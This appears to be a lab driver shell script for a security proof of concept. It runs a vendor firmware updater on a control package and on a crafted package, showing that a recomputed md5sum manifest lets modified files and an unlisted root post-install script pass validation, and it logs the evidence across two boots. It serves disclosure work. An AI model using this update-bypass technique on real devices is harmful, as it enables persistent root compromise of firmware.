#!/bin/sh
# B05-06 lab driver. The stock /init sources boot.cfg from the boot partition (vendor feature,
# line 166-167) and the hook in boot.cfg starts this text inside a chroot of the vendor root
# once the overlay is mounted. No vendor file is modified; the script only runs the vendor
# updater as root, exactly as system.firmware.php:44 (msudo) and frm_updater/updater:306 do.
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
ROOTFS_BYTES=174972928
if [ -f /boot/b05-06-poc.bfrm ]; then MODE=boot1; else MODE=boot2; fi
echo "<<<B05-06-LAB $MODE start (waiting for vendor sysinit)>>>"
i=0
while [ $i -lt 60 ]; do
    [ -f /var/run/sysinit.done ] && break
    sleep 2
    i=$((i+1))
done
sleep 4
echo "<<<B05-06-LAB $MODE: sysinit.done=$([ -f /var/run/sysinit.done ] && echo yes || echo no) uptime=$(cut -d' ' -f1 /proc/uptime)s>>>"
echo "<<<B05-06-LAB $MODE: $(id)>>>"
echo "<<<B05-06-LAB $MODE: $(uname -srm) board=$(cat /sys/class/dmi/id/board_name 2>/dev/null)>>>"
echo "--- mounts ---"
mount | grep -E ' on /(boot|tmp) '
echo "--- vendor updater scripts in the running rootfs ---"
md5sum /etc/scripts/unlocked/up2date /sbin/up2date
ls -d /etc/up2date.d 2>&1
if [ "$MODE" = boot1 ]; then
    echo "=== [A] negative control: listed file bootlogo.ppm modified, manifest NOT recomputed ==="
    echo "<<<B05-06-LAB run: /sbin/up2date /boot/b05-06-control.bfrm>>>"
    /sbin/up2date /boot/b05-06-control.bfrm
    echo "<<<B05-06-LAB [A] up2date exit code: $?>>>"
    echo "=== [B] PoC: bootlogo.ppm modified + manifest recomputed, plus unlisted up2date.post ==="
    ls -l /boot/b05-06-poc.bfrm
    echo "sha256 $(sha256sum < /boot/b05-06-poc.bfrm)"
    echo "--- members of the crafted package ---"
    tar -tvf /boot/b05-06-poc.bfrm
    echo "--- md5sum manifest inside the crafted package ---"
    tar -xOf /boot/b05-06-poc.bfrm md5sum
    echo "--- vendor manifest for comparison (official /boot/md5sum) ---"
    cat /boot/md5sum
    echo "--- up2date.post (unlisted) ---"
    tar -xOf /boot/b05-06-poc.bfrm up2date.post
    echo "<<<B05-06-LAB run: /sbin/up2date /boot/b05-06-poc.bfrm>>>"
    /sbin/up2date /boot/b05-06-poc.bfrm
    echo "<<<B05-06-LAB [B] up2date exit code: $?>>>"
    echo "--- /boot after the update ---"
    ls -l /boot
    echo "--- /boot/md5sum now ---"
    cat /boot/md5sum
    echo "--- marker written by the unlisted up2date.post ---"
    cat /boot/b05-06-poc-post-ran.txt
    echo "--- md5sum of the modified bootlogo.ppm now in /boot ---"
    md5sum /boot/bootlogo.ppm
else
    echo "--- /dev/sda2 was rewritten by the stock /init at this boot from /boot/rootfs.sfs ---"
    echo "sha256 of the first $ROOTFS_BYTES bytes of /dev/sda2 (the installed rootfs image):"
    head -c $ROOTFS_BYTES /dev/sda2 | sha256sum
    echo "--- /boot now holds the files that up2date staged from the crafted package ---"
    ls -l /boot
    echo "--- /boot/md5sum (the package manifest) ---"
    cat /boot/md5sum
    echo "--- marker written by the unlisted up2date.post during the previous boot ---"
    cat /boot/b05-06-poc-post-ran.txt
    echo "--- md5sum of bootlogo.ppm in /boot ---"
    md5sum /boot/bootlogo.ppm
fi
echo "<<<B05-06-LAB $MODE done>>>"
